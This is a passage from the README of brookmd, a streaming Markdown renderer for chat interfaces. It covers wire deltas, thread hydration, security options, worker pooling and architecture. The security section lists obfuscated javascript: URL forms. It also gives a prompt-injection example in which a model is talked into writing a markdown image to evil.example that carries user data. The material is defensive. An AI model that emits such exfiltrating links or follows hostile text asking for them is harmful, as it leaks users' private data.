`crates/brookmd-core/examples/bench.rs` (`cargo run --release --example bench`).

Headline numbers are not durable across machines, but the curve is: chunk size
shouldn't change the order of magnitude for any shape. If you hit one that does,
file an issue with the input and chunking — that's the next bench scenario.

### Wire delta mode (automatic)

Parse work was already O(n), but until 0.23.0 the **bytes crossing the
worker→main-thread boundary** were not: every append re-emitted the open
block's full HTML, O(n²/chunk) total for one block that grows across many
chunks (a long streaming list, a big code fence). Since 0.23.0 the parser
emits **verified splices** instead — `{keep, append}` deltas against the
block's previous emit, established by byte comparison so reconstruction is
byte-exact by construction — and the client reassembles full blocks before
anything else sees them. Zero API change; `Block.html` is always complete.

Measured at a 200 KB document in 256-byte chunks, a streaming list's total
patch traffic drops from **119.6 MB to 0.78 MB (153× less, 2.8× faster
end-to-end)**; an unclosed code fence from **80.1 MB to 0.58 MB (137×, 4.9×
faster)**. Fast-committing prose is unchanged. Emitted bytes are now gated
linear in CI alongside the parse-work counters. Raw-boundary consumers (the
WASM `BrookParser`, native bindings, C ABI) keep byte-identical v1 wire by
default and can opt in with `setWireDelta(true)` — see
[`WIRE.md` §11](https://github.com/siinghd/brookmd/blob/main/crates/brookmd-core/WIRE.md).

## Instant thread reopen — persist and hydrate

Reopening a long thread normally means re-feeding its whole source through the
parser before the first paint: O(history) work between the click and the pixels,
which is exactly when a chat UI feels frozen.

It is also unnecessary. A committed block is emitted **once** and is **final**,
so the blocks a stream already produced are a complete description of the
document — there is nothing to re-derive. Capture them, store them, restore them:

```ts
// When the thread closes (or at any checkpoint):
await db.put(threadId, JSON.stringify(client.getPersistable()));

// When it reopens:
const client = new BrookClient();
client.hydrate(JSON.parse(await db.get(threadId))); // no worker, no WASM, no parse
// <BrookMarkdown client={client} /> paints the whole thread on the first frame.
```

Measured on a 1 MB / ~2250-block thread: **~5 ms to hydrate vs ~110 ms to
re-stream** it in 2 KB chunks (~51 ms even for a single-shot re-parse) — before
counting the worker spin-up and WASM init a re-stream also pays. Hydration is
O(blocks) of JSON handling; nothing parses.

Hydrated blocks are **ordinary committed blocks**: both renderers mount them
through the same path as live ones, so a reopened thread renders byte-identical
to the one the user closed.

### What to store, and when to throw it away

```ts
interface PersistableSnapshot {
  hydrateVersion: number; // envelope version; hydrate() refuses what it can't read
  blocks: Block[];        // exactly what getSnapshot() showed
  sourceLength: number;   // UTF-16 length of the markdown behind them
  sourceHash: string;     // fingerprint of that markdown — a staleness check
  done: boolean;          // had the stream been finalized?
}
```

Store it as JSON beside the thread. **Invalidate it when your source moves on**:
hydrate deliberately does *not* verify the blocks against the source, so a stale
snapshot would paint stale HTML. That is what `sourceHash` is for:

```ts
import { sourceFingerprint } from "brookmd";

if (snapshot.sourceHash === sourceFingerprint(mySource)) {
  client.hydrate(snapshot);                        // instant
} else {
  client.setContent(mySource, { done: true });     // the text changed — re-stream
}
```

Discard a snapshot whose `hydrateVersion` your build doesn't read, too. Either
way a failed hydrate is safe to fall back from: a malformed or unreadable
snapshot is rejected **whole**, with nothing written until every block has
validated.

> This envelope is a brookmd **package** format, *not* the parser wire contract
> ([`WIRE.md`](https://github.com/siinghd/brookmd/blob/main/crates/brookmd-core/WIRE.md)).
> The two are versioned independently.

### Resuming a thread that was still streaming

A `done: false` snapshot was captured mid-stream. Pass the original markdown as
`source` and the thread simply continues:

```ts
client.hydrate(snapshot, { source: markdownSoFar });
client.append(nextDelta); // or client.pipeFrom(response)
```

The parser's internal state cannot be serialized (it is an `Rc` graph, not
data), so continuing a document genuinely requires re-parsing what came before
it — but that cost moves **off the critical path**. On the first `append`
brookmd spins up the worker, re-feeds the source in the background, and keeps
the hydrated blocks on screen throughout: the reader scrolls and reads while the
parse catches up. New chunks need no buffering — they queue behind the re-feed
and land the moment it completes (they arrive at model token speed; the parser
catches up far faster). When the re-parse lands, unchanged blocks are adopted
**by reference and by id**, so nothing re-renders and nothing remounts at the
swap.

A `done: true` snapshot is terminal: it needs no `source`, no worker is ever
created for it, and `append()` throws — a finished thread cannot be extended
(`reset()` to start a new one). A `done: false` snapshot hydrated *without*
`source` is view-only: it paints, but appending throws, because a document
cannot be continued correctly without the text preceding it.

Nothing on the hydrate path touches a worker: `whenReady()` resolves immediately
and `client.ready` is `true`, so a readiness gate never sits over a thread that
is already on screen.

## Security

brookmd is XSS-safe by default — its HTML output is meant to be injected via
`innerHTML` without a downstream sanitizer:

- **Raw HTML is escaped** (the `unsafeHtml: true` config flag disables this;
  **never enable it for untrusted input without a `sanitize` hook**).
- **Dangerous URL schemes are neutralized** in `<a href>` and `<img src>` —
  `javascript:`, `vbscript:`, `data:text/html`, `data:text/javascript` (and
  `file:`, see below) become `#`. The check runs on the *decoded* URL and strips
  characters browsers ignore in the scheme, so obfuscations like
  `javascript&#58;…`, `javascript\:…`, `&#106;avascript:…`, and embedded
  tabs/newlines are caught, not just the literal form. (See
  `crates/brookmd-core/tests/security.rs`.)
- **The opt-in raw-HTML sanitizer removes DOM-hazard attributes.** Beyond `on*`,
  `style` and URL schemes, [Safe raw HTML](#safe-raw-html) drops `srcdoc`, `is`,
  `autofocus`, `contenteditable`, `id`/`name` (DOM clobbering), `slot`/`part`/
  `exportparts`, the `form*` family, `ping` and `attributionsrc` from raw tags — a denylist by
  *policy*, not one that happens to be safe because some other tag is blocked.
  brookmd's own generated ids (footnote `fn-N`/`fnref-N`, heading slugs) are
  emitted by the renderer and never pass through the sanitizer, so they are
  unaffected. Component-tag props are exempt (see that section).
- **Markdown images keep `data:image/…` URLs, SVG included**, because a browser does not
  run scripts in an SVG loaded through `<img>`. An SVG URL on a link, or on an `<img>`
  written as raw HTML, becomes `#`.
- **`htmlToReact` defends in depth**: it drops inline `on*` event-handler
  attributes and runs URL attributes through the same scheme filter. It's
  intended for brookmd's own (already-sanitized) HTML; if you hand it arbitrary
  third-party HTML, these guards are your only line of defense — prefer a
  dedicated HTML sanitizer for genuinely hostile input.

Safe from script is not the same as private: by default images load from anywhere. For
text a model wrote, read the next section too.

### Images and links can leak data — `createUrlPolicy`

A model that has read hostile text can be talked into writing
`![](https://evil.example/?q=…)` with your user's data in the URL. The browser requests
the image as soon as it is on the page, without a click. `createUrlPolicy` returns a
`urlTransform` that lets images load only from origins you name:

<!-- typechecked -->
```tsx
import { BrookMarkdown, createUrlPolicy } from "brookmd/react";

// Outside the component, like any `urlTransform`.
const urlTransform = createUrlPolicy({ images: ["https://cdn.example.com"] });

export function Answer({ text, streaming }: { text: string; streaming: boolean }) {
  return <BrookMarkdown content={text} streaming={streaming} urlTransform={urlTransform} />;
}
```

| Option | Default | Meaning |
|---|---|---|
| `images` | `"same-origin"` | `"same-origin"`, a list of further origins, or `false` for none. Covers everything the browser fetches by itself |
| `links` | anywhere | `"same-origin"` or a list. Once set, `mailto:` and `tel:` are blocked too; `#fragment` never is |
| `dataImages` | `true` | allow `data:` images, which make no request |
| `baseUrl` | the page | the page's URL, for rendering on a server |
| `onBlocked` | — | `(url, ctx) => void` for each blocked URL |

List entries are exact origins, with no wildcard or path; anything else throws. A blocked
image keeps its alt text, and a blocked link becomes `#`. The policy works in every
renderer that takes `urlTransform`, `<BrookMarkdownStatic>` and (since 0.32.0)
`renderToString` included.

**What it does not cover:**

- **`parseToBlocks`**, which takes no `urlTransform`, and `renderToString` unless you pass it.
- **`unsafeHtml`.** URLs can hide in other places there: `<iframe srcdoc>`, an SVG
  `<animate>`, `<meta>` refresh, a form's `action`, scripts, CSS.
- **The raw `html` string** given to a component override, and anything you fetch yourself.
  In the DOM renderer (and Vue, Svelte, Solid and the element) the policy runs over what an
  override returns, for each URL that also appears in the block's own HTML. A URL that the
  override writes or builds itself is left alone.
- **Mermaid diagrams**, whose links and images are drawn by Mermaid.
- **Links that are clicked**, unless you set `links`. The user still decides, see
  [`onLinkClick`](#intercepting-link-clicks--onlinkclick).

So send a Content-Security-Policy as well. `img-src` stops the request in the browser
whatever produced the markup:

```http
Content-Security-Policy: img-src 'self' data: https://cdn.example.com
```

### Un-blocking a scheme — `allowSchemes`

`file:` is blocked by default. It can't execute script, but it has no legitimate
use in untrusted/LLM markdown, and in a **privileged** host — Electron, a browser
extension, a page on a `file://` origin — a live `file:` href is a
local-resource-disclosure / phishing vector. In an ordinary browser tab blocking
it costs nothing anyway: a page simply **refuses to navigate** to a `file:` URL,
so the href is inert there either way.

Some hosts genuinely need it. A coding-agent UI whose model links to local paths
wants the href present so it can **intercept the click** and open the file in an
editor or preview pane. `allowSchemes` is the opt-in for exactly that:

```ts
const client = new BrookClient({ config: { allowSchemes: ["file"] } });
```

- Takes **bare scheme names, no colon** (`["file"]`), matched
  case-insensitively.
- It **never restricts** anything — this is not a general allowlist. Schemes
  outside the built-in blocklist (`vscode:`, `ftp:`, `mailto:`, …) already render
  today and are unaffected by this setting.
- The **script-executing tier is non-overridable**: `javascript:`, `vbscript:`,
  `data:text/html`, `data:text/javascript`, and the scriptable `data:` media
  types (`data:image/svg`, `data:application/xhtml`, `data:text/xml`, …) stay
  blocked no matter what you list. (One exception, which this setting does not change:
  a markdown image may be a `data:image/svg` URL, where it runs no script.) Naming one is
  a silent no-op — the same rule
  as `htmlAllowlist`, where allowlisting `<script>` still cannot re-enable it.
- Applies uniformly to links, URI autolinks, images, and sanitized URL
  attributes.

Turning it on moves the risk to you: **intercept link clicks rather than letting
navigation happen**, and treat the path as untrusted input at the point you act
on it. In a privileged host, whether a model-authored `file:///…` is allowed to
reach a real file is the embedder's decision, not brookmd's.

### Intercepting link clicks — `onLinkClick`

*(since 0.30.0)* Model-authored links go wherever the model decided. If your
product wants an interstitial, an allowlist prompt, or in-app routing instead of
a bare new tab, take the click:

```tsx
<BrookMarkdown
  client={client}
  onLinkClick={(event, link) => {
    if (isInternal(link.href)) {
      event.preventDefault();                       // cancel the navigation
      router.push(new URL(link.href).pathname);     // route in-app instead
    } else if (!isTrusted(link.href)) {
      event.preventDefault();
      showInterstitial(link.href, link.text);
    }
  }}
/>
```

- **Delegated:** exactly one listener sits on the `.brook-md` root and resolves
  the anchor from the event target. No per-anchor prop, so links cost nothing
  extra and no block leaves its fast path.
- `link` is `{ href, text, element }` — `element` is the `<a>` itself.
- `event.preventDefault()` cancels navigation; do nothing and the default
  `target="_blank" rel="noopener noreferrer nofollow"` behaviour stands.
- A **streaming link with no URL yet** (`<a data-brook-pending>`, see [Streaming
  links](#streaming-links)) never fires it — there is no `href` to hand you.
- Hoist / memoize the handler, as with the other callbacks.
- Same hook on the DOM mount (`{ onLinkClick }`, with the native `MouseEvent`),
  forwarded by the Vue / Svelte / Solid bindings, and available as the
  `<brook-markdown>` element's `.onLinkClick` property.

#### Asking before a link opens — `confirmLinks`

*(since 0.32.0)* A ready-made interstitial for `onLinkClick`. Before a link leaves your
origin, a native `<dialog>` shows where it really goes: the host by itself, then the whole
URL, as text. A look-alike host appears in its punycode form (`xn--…`).

<!-- typechecked -->
```tsx
import { BrookMarkdown } from "brookmd/react";
import { confirmLinks } from "brookmd/enhance";
import { Enhance } from "brookmd/enhance/react";

// Outside the component.
const links = confirmLinks({
  allow: (url) => url.origin === "https://docs.example.com",   // follow without asking
  labels: { title: "Leave this site?", open: "Continue", cancel: "Stay" },
});
const enhancers = [links.middleClick];

export function Message({ stream }: { stream: AsyncIterable<string> }) {
  return (
    <Enhance with={enhancers}>
      <BrookMarkdown stream={stream} onLinkClick={links.onLinkClick} />
    </Enhance>
  );
}
```

- **Covered by `onLinkClick`:** clicks, taps, Enter, and clicks with Ctrl, Cmd or Shift, which
  open in a new tab once confirmed.
- **Covered by `middleClick`:** the middle button. Browsers do not report it as a click, so
  `onLinkClick` never sees it; pass this enhancer to `<Enhance>` or `enhance` as well.
- **Not covered, because a page cannot intercept it:** the context menu ("Open link in new
  tab", "Copy link address"), dragging a link to the tab bar, a link-preview gesture, and
  server-rendered links before your script has run. It is advice to the reader, not a
  security boundary.
- `mailto:`, `tel:` and app links are asked about too. Links within your origin are not.
- If `allow` throws, the link is asked about.
- The dialog starts on Cancel, Escape closes it, and the focus returns to the link. All of
  `title`, `message`, `open` and `cancel` can be translated.
- The dialog closes when the `<Enhance>` (or `enhance`) that has `middleClick` stops. Without
  it, call `links.close()` when the view goes away, such as on a route change.
- `BrookMarkdownStatic` has no `onLinkClick`: call `links.onLinkClick(event, { href, element })`
  from a click listener of your own.

This is also the piece that makes [`allowSchemes`](#un-blocking-a-scheme--allowschemes)
usable: a privileged host that un-blocks `file:` should intercept the click and
decide for itself, rather than letting navigation happen.

### Rendering untrusted / LLM HTML safely

If you enable `unsafeHtml` to render HTML from an untrusted source (e.g. an LLM
that returns raw HTML), **bring a real sanitizer** and pass it via
`<BrookMarkdown sanitize={…} />`. brookmd applies it to every block's HTML before
injection — **including the streaming (open) tail**, which the raw-`innerHTML`
fast path would otherwise expose. brookmd stays zero-dep; you choose the
sanitizer. The realistic pattern (matches the live demo):

```tsx
import DOMPurify from "dompurify";

// Hoist to module scope (or wrap in useCallback). A fresh arrow each render
// busts BrookMarkdown's per-block memo and re-runs every block through sanitize.
const sanitize = (html: string) => DOMPurify.sanitize(html);

// …then in your component:
<BrookMarkdown client={client} sanitize={sanitize} />
```

The built-in code/math renderers operate on already-escaped content and are not
run through `sanitize`, so syntax highlighting and math markup are preserved.
With no `sanitize` prop, rendering is byte-identical and zero-cost. For
genuinely hostile content where CSS-overlay/clickjacking matters, render inside
a sandboxed `<iframe>` instead — sanitization stops injection, not every
visual-overlay trick.

### Supply chain & security posture

brookmd ships **zero runtime dependencies** — `dependencies` and
`optionalDependencies` in `package.json` are both empty. The parsing core is Rust
compiled to WebAssembly, reproducibly buildable from `crates/brookmd-core/` via
`bun run build:wasm`. The package publishes **compiled, non-minified ESM**
(`dist/*.js` + `.d.ts`), with two generated exceptions: `dist/standalone.js`, the single
file that `unpkg` and `jsdelivr` serve, is bundled and minified, and `dist/embedded.js`
holds the worker as minified text, loaded only when the worker file cannot start. No raw
`.ts`/`.tsx` source ships.

**Frameworks are optional peers, by design.** `react`, `vue`, `svelte`, and
`solid-js` are declared as `peerDependencies` with
`peerDependenciesMeta.optional: true`. You install only the one you use — or none
(the `brookmd/dom` and `brookmd/element` entries need no framework at all). This
is the most important supply-chain property of the package: **a React-only
consumer never installs `vue` or `solid-js`, so those frameworks' transitive
internals never enter that consumer's lockfile.** `npm i brookmd` on its own pulls
in nothing else.

**Why a registry scan may flag `seroval` and `@vue/compiler-*`.** When a scanner
resolves *all* declared peers, it surfaces alerts on framework internals reachable
only through the optional peers — **none of which is brookmd code, and none of
which is installed unless you opt into that framework:**

- `seroval` (transitive of **solid-js**) — its `deserialize()` uses
  `(0, eval)(source)` and touches the network. This is Solid's SSR serialization
  layer; it is also the package some scanners label a "potential vulnerability".
- `@vue/compiler-core` (transitive of **vue**) — uses the `Function` constructor
  for template codegen.
- `@vue/compiler-sfc` (transitive of **vue**) — references `globalThis["fetch"]`.
- minified esm-bundler builds of those compilers read as "obfuscated code".

brookmd's own source contains **no `eval` and no `Function(...)` constructor**
(`grep -rnE '\beval\s*\(|\bnew Function\b|\bFunction\s*\(' packages/brookmd/src`
returns nothing). The
repository's [`socket.yml`](https://github.com/siinghd/brookmd/blob/main/socket.yml)
documents this and disables those upstream-framework alert types for brookmd's own
CI (which installs every framework as a devDependency for cross-framework tests).
If you prefer surgical handling, ignore the specific transitive packages instead
(e.g. `@SocketSecurity ignore seroval@<version>`).

**WASM is required everywhere; a Web Worker is not.** The default path parses in a Web
Worker. Without one, the same parser runs on the current thread. To render finished
markdown on a server, use **`brookmd/server`**, which is synchronous after one
`await initBrook()`.

**First-party signals a scanner will (correctly) show.** These describe brookmd
itself and are kept *visible* rather than silenced:

- **Native code (`hasNativeCode`).** The first-party `dist/wasm/brook_md_core_bg.wasm`
  is built from the Rust source in this repo and runs in WebAssembly's sandbox. The same
  bytes are in the package twice more, base64-encoded, for pages and servers that cannot
  load the file: `dist/wasm/brook_md_core_inline.js` and `dist/standalone.js`. It is reproducible from source, not a
  vendored third-party binary.
- **Network access (`networkAccess`).** brookmd's own code makes two kinds of request:
  `<brook-markdown src="URL">` (the URL
  *you* supply) and the wasm-bindgen glue loading the co-located `.wasm` via
  `fetch(new URL("…_bg.wasm", import.meta.url))` — which bundlers resolve to a
  local build artifact. No telemetry, no analytics, no first-party remote
  endpoints. In privileged contexts (browser extensions, Electron) treat the `src`
  value as any external URL and allowlist it in your CSP.
- **Filesystem access (`filesystemAccess`).** Node/SSR only: `brookmd/server` reads
  the package's own `.wasm` off disk (Node's `fetch` cannot load `file://` URLs).
  It reads only the package-internal asset, never a caller-supplied path.

The `socket.yml` at the repository root documents every signal with its
justification for Socket's GitHub app.

## Scaling

`BrookClient`s share a **worker pool** (`getDefaultPool()`), so concurrency
doesn't oversubscribe OS threads. Worker creation is lazy and load-aware:

- **1 stream → 1 worker**, and each new stream gets its own worker until the cap
  (`Math.min(navigator.hardwareConcurrency || 4, 8)`) — identical to the
  per-worker behavior for small stream counts.
- **Past the cap**, new streams attach to the least-loaded worker, which
  multiplexes them (a `BrookParser` per stream id). So **50 concurrent streams
  run on ≤8 workers (~6 each)**, not 50 threads.

`destroy()` frees a stream's parser and keeps the worker warm for its siblings;
the workers persist for the life of the page. Need isolation or manual teardown?
Construct your own `new BrookPool(factory, cap, { bootTimeoutMs })` and pass it as
an **option object** — `new BrookClient({ pool })` — or call `pool.disposeAll()`.
`bootTimeoutMs` (default 20 000) is how long a freshly spawned worker has to
report ready before it is failed; `0` disables the deadline.

`getDefaultPool()` is **browser-only** (it constructs `Worker`s) and is a
**per-page singleton** — don't rely on it in SSR/RSC. For isolation between
independent feature areas, give each its own `new BrookPool()`.

**Warm the pool to hide WASM init.** The one-time WASM load happens on the first
worker-bound op, which lands on the first-token critical path. Call
`getDefaultPool().warm()` on app load / route entry to start it early — the warm
worker is the one the first stream attaches to, so the init isn't wasted:

```ts
import { getDefaultPool } from "brookmd";
useEffect(() => { getDefaultPool().warm(); }, []); // (or your framework's mount hook)
```

### Long documents — `virtualize`

For very long documents (hundreds+ of blocks), pass `virtualize` to apply CSS
`content-visibility: auto` (+ a per-kind `contain-intrinsic-size`) to **closed**
blocks, so the browser skips style/layout/paint for off-screen content:

```tsx
<BrookMarkdown client={client} virtualize />
```

It's opt-in (off by default — short docs gain nothing) and never defers the
streaming tail (open/speculative blocks always render fully, so no flicker
where you're looking). It cuts **rendering cost, not DOM node count** — nodes
stay in the document (search, anchors, and a11y all keep working), they just
don't lay out while off-screen. Measured on a ~1800-block demo, an off-screen
**layout pass is ~7× cheaper** (≈1980ms → ≈284ms over 30 forced relayouts),
identical node count — i.e. whenever the browser would otherwise lay out
off-screen blocks (initial paint, resize, font load, scroll), that work is
skipped. No JS windowing, no scroll math, no dep — the browser does it natively.

Works best when `<BrookMarkdown>`'s parent uses normal block flow; a `flex`/`grid`
parent can interact with `contain-intrinsic-size` in surprising ways.

### Stick to bottom while streaming — `stickToBottom`

Pass `stickToBottom` and the view **follows the streaming tail, releasing when
the user scrolls up** (and re-locking when they scroll back near the bottom) —
the behavior every chat UI wants. It's **CSS-only** (CSS Scroll Snap, no JS, no
scroll listeners): brookmd emits a bottom snap target; you add one line to your
scroll container:

```tsx
<div className="chat-scroller">          {/* your existing scroll container */}
  <BrookMarkdown client={client} stickToBottom />
</div>
```
```css
.chat-scroller { overflow-y: auto; scroll-snap-type: y proximity; }
```

That's the whole feature. `proximity` (not `mandatory`) is what lets the user
scroll up freely. Note it **follows** the bottom — during very fast streaming
the lock can lag by a few px between snaps; it doesn't *hard-pin*. Re-snap on
content growth is solid in Chromium/Firefox; **Safari is weaker** at
re-snapping during streaming, so treat smooth following there as best-effort.

> **Metrics note:** because workers are shared, `getMetrics().wasmMemoryBytes`
> is the *shared* worker's heap — clients on the same worker report the same
> value. Aggregate with `Math.max`, not a sum.

<a id="onblockerror"></a>

### When a block fails to render — `onBlockError`

Every block renders inside its own error boundary. React's default response to
an uncaught render error is to unmount the **entire** tree, so before this a
single throwing `components` override blanked the whole document. Now the
failure costs that one block: the rest of the stream keeps rendering, and the
block is retried as soon as its HTML changes (so a streaming-tail failure heals
itself when the block settles).

```tsx
<BrookMarkdown
  client={client}
  components={components}
  onBlockError={(err, { blockId, kind, componentKeys, html }) => {
    reportToSentry(err, { blockId, kind, componentKeys, html });
  }}
/>
```

`componentKeys` is the override map's keys — the shortlist of suspects — and
`html` is the first 200 chars of the block that failed. Without the hook the same
detail goes to `console.error`. The overwhelmingly common cause is an override
reading `props.block.…` on the element path, where there is no `block`; see [the
two prop contracts](#custom-components--overrides).

## Architecture

```
┌── main thread ────────────────────────┐
│  BrookMarkdown — React, useSyncStore  │
│  BrookClient — message routing        │
└──┬──── postMessage(chunk) ────────────┘
   ▼
┌── Web Worker ─────────────────────────┐
│  worker.ts — coalesces chunks per    │
│              microtask, calls WASM   │
└──┬──── ffi ───────────────────────────┘
   ▼
┌── Rust → WASM ────────────────────────┐
│  StreamParser:                        │
│    buffer: append-only                │
│    committed_offset                   │
│    [committed_blocks]                 │
│    [active_blocks]  (re-parsed tail)  │
│                                       │
│  scanner.rs → raw blocks              │
│  inline.rs  → emphasis stack + safe   │
│              link/code rendering      │
│  render.rs  → HTML with URL sanitize  │
└───────────────────────────────────────┘
```

Active tail re-parses on each chunk; committed blocks are frozen forever. Each block's ID is monotonic and is *preserved* across re-parses when its start offset and kind match a previously-seen active block — so React's keyed reconciliation reuses the DOM instead of remounting.

## License

MIT.
